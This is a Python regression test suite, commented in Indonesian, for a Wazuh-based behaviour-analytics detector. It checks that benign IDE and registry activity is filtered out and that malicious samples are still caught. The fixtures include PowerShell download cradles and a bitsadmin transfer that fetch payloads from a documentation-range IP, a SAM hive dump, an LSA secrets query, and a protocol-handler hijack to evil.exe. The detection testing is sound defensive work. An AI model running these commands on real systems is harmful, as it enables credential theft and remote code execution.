"""
Regression Test Suite: Perbaikan Anti-Banjir Alert Enterprise (Alert #459-#463, P1-P6).
Memverifikasi:
1. P1: EID 4104 shellIntegration.ps1 resmi IDE (VS Code / Antigravity / Cursor / Windsurf) tersaring
   dan tidak menaikkan hard_evasion_lolbin_count, sedangkan cradle malicious di dalamnya tetap tertangkap.
2. P2: Wazuh Rule 92213 tidak lagi memicu T1105 (C2) palsu, sementara bitsadmin /transfer & certutil -urlcache tetap T1105.
3. P3: reg.exe query metadata software non-kredensial (Python/Steam/dll.) & export protocol HKCU\\Classes\\<app>
   dari induk aplikasi non-shell bersih dari recon; sementara SAM/Run/shell-parent/reg add tetap terdeteksi.
4. P4: Wrapper powershell.exe developer/AI IDE (DefaultWebProxy/git/python/node/Get-ChildItem/Select-String)
   bersih dari recon; sementara -enc/DownloadString/whoami/schtasks/reg add/induk Office tetap terdeteksi.
5. P5: Filter target jaringan multicast/link-local/Tailscale/wpad/telemetri & plumbing OEM/updater
   (sementara IP C2 publik & file di \\Temp\\ tetap dipantau).
6. P6: System prompt LLM melarang klaim "manipulasi registry" untuk bukti baca-saja (reg query/export).
"""

from __future__ import annotations

import json
import sys
import tempfile
from pathlib import Path
from unittest.mock import patch

ROOT_DIR = Path(__file__).resolve().parents[1]
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))

from backend import llm_explainer
from backend.inference_engine import UEBAInferenceEngine
from backend.mitre_mapper import map_forensic_to_mitre
from collector.collector_wazuh import CrossOSCollector, _is_noise_network_target


def _win_rec(
    eid: str,
    eventdata: dict,
    *,
    channel: str = "Microsoft-Windows-Sysmon/Operational",
    rule_id: str = "67027",
    second: int = 10,
) -> str:
    return json.dumps({
        "timestamp": f"2026-12-30T19:30:{second:02d}.000+0800",
        "agent": {"id": "002", "name": "WIN-NEW-02"},
        "rule": {"id": rule_id, "level": 5},
        "data": {"win": {
            "system": {"eventID": str(eid), "channel": channel},
            "eventdata": eventdata,
        }},
    })


def _collect(lines: list[str]) -> tuple[dict | None, dict | None]:
    with tempfile.TemporaryDirectory() as td:
        col = CrossOSCollector(state_path=Path(td) / "s.json", rules_path=ROOT_DIR / "config" / "ueba_rules.json")
        for ln in lines:
            col.ingest_line(ln)
        if not col.open_buckets:
            return None, None
        bkey = next(iter(col.open_buckets.keys()))
        p, _ = col.build_evaluate_payload(col.open_buckets[bkey])
        return p["features"], p["forensic_evidence"]


def test_p1_eid4104_ide_shell_integration() -> None:
    # Bersih untuk VS Code, Antigravity IDE, Cursor
    for ide_path in (
        r"C:\Users\ANDRA\AppData\Local\Programs\Antigravity IDE\resources\app\out\vs\workbench\contrib\terminal\common\scripts\shellIntegration.ps1",
        r"C:\Users\budi\AppData\Local\Programs\Microsoft VS Code\resources\app\out\vs\workbench\contrib\terminal\common\scripts\shellIntegration.ps1",
        r"C:\Users\siti\AppData\Local\Programs\cursor\resources\app\out\vs\workbench\contrib\terminal\common\scripts\shellIntegration.ps1",
    ):
        feats, fe = _collect([
            _win_rec(
                "4104",
                {
                    "user": "WIN-NEW-02\\andra",
                    "path": ide_path,
                    "scriptBlockText": "# Copyright (c) Microsoft Corporation\nfunction Global:Prompt { Invoke-Expression $hook }",
                },
                channel="Microsoft-Windows-PowerShell/Operational",
                rule_id="92104",
            )
        ])
        assert feats is None and fe is None, f"shellIntegration.ps1 seharusnya tersaring: {ide_path} => {feats}"

    # Tetap tangkap bila ada DownloadString / FromBase64String meski menyamar di path shellIntegration.ps1
    feats_bad, fe_bad = _collect([
        _win_rec(
            "4104",
            {
                "user": "WIN-NEW-02\\andra",
                "path": r"C:\Users\ANDRA\AppData\Local\Programs\Antigravity IDE\resources\app\out\vs\workbench\contrib\terminal\common\scripts\shellIntegration.ps1",
                "scriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.1/x.ps1')",
            },
            channel="Microsoft-Windows-PowerShell/Operational",
            rule_id="92104",
        )
    ])
    assert feats_bad and fe_bad["hard_evasion_lolbin_count"] >= 1, (feats_bad, fe_bad)


def test_p2_rule_92213_no_false_t1105() -> None:
    m_fp = map_forensic_to_mitre(
        {"sample_command_lines": ["git.exe status"], "triggered_wazuh_rules": ["92213"]},
        {"total_events": 100}, "", os_type="windows",
    )
    assert not any(m["technique_id"] == "T1105" for m in m_fp), m_fp

    m_bits = map_forensic_to_mitre(
        {"sample_command_lines": ["bitsadmin /transfer myjob http://198.51.100.1/a.exe C:\\Temp\\a.exe"], "triggered_wazuh_rules": ["67027"]},
        {"total_events": 5}, "", os_type="windows",
    )
    assert any(m["technique_id"] == "T1105" for m in m_bits), m_bits


def test_p3_reg_readonly_and_safe_protocol_export() -> None:
    safe_regs = [
        ("antigravity ide.exe", r"C:\WINDOWS\system32\reg.exe QUERY HKCU\SOFTWARE\Python\PythonCore\3.12\InstallPath /reg:64"),
        ("antigravity ide.exe", r"C:\WINDOWS\system32\reg.exe QUERY HKLM\SOFTWARE\Python /reg:32"),
        ("discord.exe", r"reg query HKCU\Software\Valve\Steam /v SteamPath"),
        ("discord.exe", r"C:\WINDOWS\System32\reg.exe export HKEY_CURRENT_USER\Software\Classes\Discord\shell\open\command C:\Users\ANDRA\AppData\Local\Temp\discord-protocol-TYuhZQ\command.reg /y"),
    ]
    lines = [
        _win_rec("1", {
            "user": "WIN-NEW-02\\andra",
            "parentImage": f"C:\\Apps\\{par}",
            "image": "C:\\WINDOWS\\System32\\reg.exe",
            "commandLine": cmd,
        }, second=10 + i)
        for i, (par, cmd) in enumerate(safe_regs)
    ]
    feats, _ = _collect(lines)
    assert feats and feats["recon_or_admin_cmd_count"] == 0, feats

    bad_regs = [
        ("cmd.exe", r"reg query HKCU\SOFTWARE\Python"),
        ("explorer.exe", r"reg.exe save HKLM\SAM C:\Temp\sam.hiv"),
        ("discord.exe", r"reg.exe add HKCU\Software\Classes\Discord\shell\open\command /d evil.exe /f"),
        ("pycharm64.exe", r"reg query HKLM\SECURITY\Policy\Secrets"),
        ("pycharm64.exe", r"reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run"),
    ]
    for par, cmd in bad_regs:
        fb, _ = _collect([
            _win_rec("1", {
                "user": "WIN-NEW-02\\andra",
                "parentImage": f"C:\\Apps\\{par}",
                "image": "C:\\WINDOWS\\System32\\reg.exe",
                "commandLine": cmd,
            })
        ])
        assert fb and fb["recon_or_admin_cmd_count"] == 1, f"Seharusnya terdeteksi: {par} -> {cmd} => {fb}"


def test_p4_developer_powershell_wrapper() -> None:
    safe_ps = [
        r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -Command "[System.Net.WebRequest]::DefaultWebProxy = New-Object System.Net.WebProxy($env:HTTP_PROXY); $env:TEMP = $env:_TEMP; try { $OutputEncoding = [System.Text.UTF8Encoding]::new($false) } catch {}; git -C ueba-wazuh-system status --short --branch"',
        r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -Command "try { $OutputEncoding = [System.Text.UTF8Encoding]::new($false) } catch {}; git -C ueba-wazuh-system push origin main"',
        r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -Command "node --check ueba-wazuh-system/frontend/app.js"',
    ]
    lines = [
        _win_rec("1", {
            "user": "WIN-NEW-02\\andra",
            "parentImage": "C:\\Users\\ANDRA\\AppData\\Local\\Programs\\Antigravity IDE\\agy.exe",
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "commandLine": cmd,
        }, second=10 + i)
        for i, cmd in enumerate(safe_ps)
    ]
    feats, _ = _collect(lines)
    assert feats and feats["recon_or_admin_cmd_count"] == 0, feats

    bad_ps = [
        ("agy.exe", r'powershell.exe -Command "[System.Net.WebRequest]::DefaultWebProxy = New-Object System.Net.WebProxy($env:HTTP_PROXY); whoami /all"'),
        ("agy.exe", r'powershell.exe -Command "git status; IEX (New-Object Net.WebClient).DownloadString(\'http://198.51.100.1/s.ps1\')"'),
        ("WINWORD.EXE", r'powershell.exe -Command "git status"'),
    ]
    for par, cmd in bad_ps:
        fb, _ = _collect([
            _win_rec("1", {
                "user": "WIN-NEW-02\\andra",
                "parentImage": f"C:\\Apps\\{par}",
                "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "commandLine": cmd,
            })
        ])
        assert fb and (fb["recon_or_admin_cmd_count"] >= 1 or fb["encoded_or_lolbin_count"] >= 1), f"Seharusnya terdeteksi: {par} -> {cmd}"


def test_p5_noise_targets_and_plumbing_and_p6_llm_guard() -> None:
    for noise_t in ("224.0.0.251", "ff02:0:0:0:0:0:0:fb", "fe80:0:0:0:ace0:e8ff:feb4:8ac7", "fd7a:115c:a1e0:0:0:0:473a:f33d", "100.89.243.60", "10.0.0.0", "wpad", "aefd.nelreports.net", "incoming.telemetry.mozilla.org", "ecs.office.com", "dns.google.com", "mozilla.cloudflare-dns.com"):
        assert _is_noise_network_target(noise_t), f"Seharusnya disaring: {noise_t}"
    for real_t in ("198.51.100.42", "8.8.8.8", "192.168.1.50"):
        assert not _is_noise_network_target(real_t), f"Tidak boleh disaring: {real_t}"

    # Plumbing updater/OEM dari Program Files tersaring; tapi dari \Temp\ tetap ditangkap
    f_plumb, _ = _collect([
        _win_rec("1", {"user": "WIN-NEW-02\\andra", "image": "C:\\Program Files\\Mozilla Firefox\\pingsender.exe", "commandLine": "pingsender.exe"}),
        _win_rec("1", {"user": "WIN-NEW-02\\andra", "image": "C:\\Program Files\\NVIDIA Corporation\\nvshim.exe", "commandLine": "nvshim.exe"}),
    ])
    assert f_plumb is None, f_plumb

    f_spoof, _ = _collect([
        _win_rec("1", {"user": "WIN-NEW-02\\andra", "image": "C:\\Users\\ANDRA\\AppData\\Local\\Temp\\pingsender.exe", "commandLine": "pingsender.exe --evil"}),
    ])
    assert f_spoof and f_spoof["encoded_or_lolbin_count"] >= 1, f_spoof

    # P6: Cek aturan #9 di system prompt LLM
    captured = {}

    class _FakeResp:
        status_code = 200
        text = "{}"
        def json(self):
            return {"choices": [{"message": {"content": "OK"}}]}

    def _fake_post(url, headers=None, json=None, timeout=None):
        captured["system"] = json["messages"][0]["content"]
        return _FakeResp()

    with patch.object(llm_explainer.requests, "post", side_effect=_fake_post):
        llm_explainer._call_openai_compatible(
            cfg={"base_url": "https://api.openai.com/v1", "model": "gpt-4o-mini", "api_key": "k", "timeout_seconds": 5, "is_openrouter": False, "provider_label": "OpenAI", "extra_headers": {}},
            user_payload="test",
            untrusted_evidence={"sample_command_lines": ["reg query HKCU\\SOFTWARE\\Python"]},
        )
    assert "manipulasi registry" in captured.get("system", "") and "reg query" in captured.get("system", ""), captured


def test_combined_alert463_clean() -> None:
    eng = UEBAInferenceEngine()
    eng.load()
    # Simulasi kombinasi nyata Alert #463 (dengan collector sudah terbaru):
    # Edge AutoLaunch + PlatformExperiencesHelper_OnUnlock + IDE shellIntegration.ps1 + reg query/export Discord + powershell IDE + telemetry EID 3
    lines = [
        _win_rec("4698", {"subjectUserName": "andra", "taskName": "\\PlatformExperiencesHelper_OnUnlock"}, channel="Security", rule_id="60109", second=1),
        _win_rec("13", {"user": "WIN-NEW-02\\andra", "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", "targetObject": "HKU\\S-1-5-21\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\MicrosoftEdgeAutoLaunch_ABC"}, second=2),
        _win_rec("4104", {"user": "WIN-NEW-02\\andra", "path": r"C:\Users\ANDRA\AppData\Local\Programs\Antigravity IDE\resources\app\out\vs\workbench\contrib\terminal\common\scripts\shellIntegration.ps1", "scriptBlockText": "Invoke-Expression $hook"}, channel="Microsoft-Windows-PowerShell/Operational", rule_id="92104", second=3),
        _win_rec("1", {"user": "WIN-NEW-02\\andra", "parentImage": "C:\\Users\\ANDRA\\AppData\\Local\\Discord\\discord.exe", "image": "C:\\WINDOWS\\System32\\reg.exe", "commandLine": r"C:\WINDOWS\System32\reg.exe export HKEY_CURRENT_USER\Software\Classes\Discord\shell\open\command C:\Users\ANDRA\AppData\Local\Temp\discord-protocol-TYuhZQ\command.reg /y"}, second=4),
        _win_rec("1", {"user": "WIN-NEW-02\\andra", "parentImage": "C:\\Users\\ANDRA\\AppData\\Local\\Discord\\discord.exe", "image": "C:\\WINDOWS\\System32\\reg.exe", "commandLine": r"reg query HKCU\Software\Valve\Steam /v SteamPath"}, second=5),
        _win_rec("1", {"user": "WIN-NEW-02\\andra", "parentImage": "C:\\Users\\ANDRA\\AppData\\Local\\Programs\\Antigravity IDE\\agy.exe", "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "commandLine": r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -Command "[System.Net.WebRequest]::DefaultWebProxy = New-Object System.Net.WebProxy($env:HTTP_PROXY); git status"'}, second=6),
        _win_rec("3", {"user": "WIN-NEW-02\\andra", "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", "destinationIp": "100.89.243.60"}, second=7),
        _win_rec("3", {"user": "WIN-NEW-02\\andra", "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", "destinationIp": "224.0.0.251"}, second=8),
    ]
    feats, fe = _collect(lines)
    assert feats is not None
    assert feats["recon_or_admin_cmd_count"] == 0, feats
    assert feats["persistence_or_account_mod_count"] == 0, feats
    assert feats["encoded_or_lolbin_count"] == 0, feats
    assert fe["hard_evasion_lolbin_count"] == 0, fe
    assert fe["observed_targets"] == [], fe["observed_targets"]
    mitre = map_forensic_to_mitre(fe, feats, "", os_type="windows")
    res = eng.evaluate_windows_v3_profiling(features_dict=feats, profile_baseline="Privileged_Staff", mitre_techniques=mitre, forensic_evidence=fe)
    assert res["hybrid_ensemble"]["severity"] == "NORMAL", res["hybrid_ensemble"]


if __name__ == "__main__":
    test_p1_eid4104_ide_shell_integration()
    test_p2_rule_92213_no_false_t1105()
    test_p3_reg_readonly_and_safe_protocol_export()
    test_p4_developer_powershell_wrapper()
    test_p5_noise_targets_and_plumbing_and_p6_llm_guard()
    test_combined_alert463_clean()
    print("[PASS] Seluruh 6 uji anti-banjir Alert #459-#463 (P1-P6) lulus 100%.")
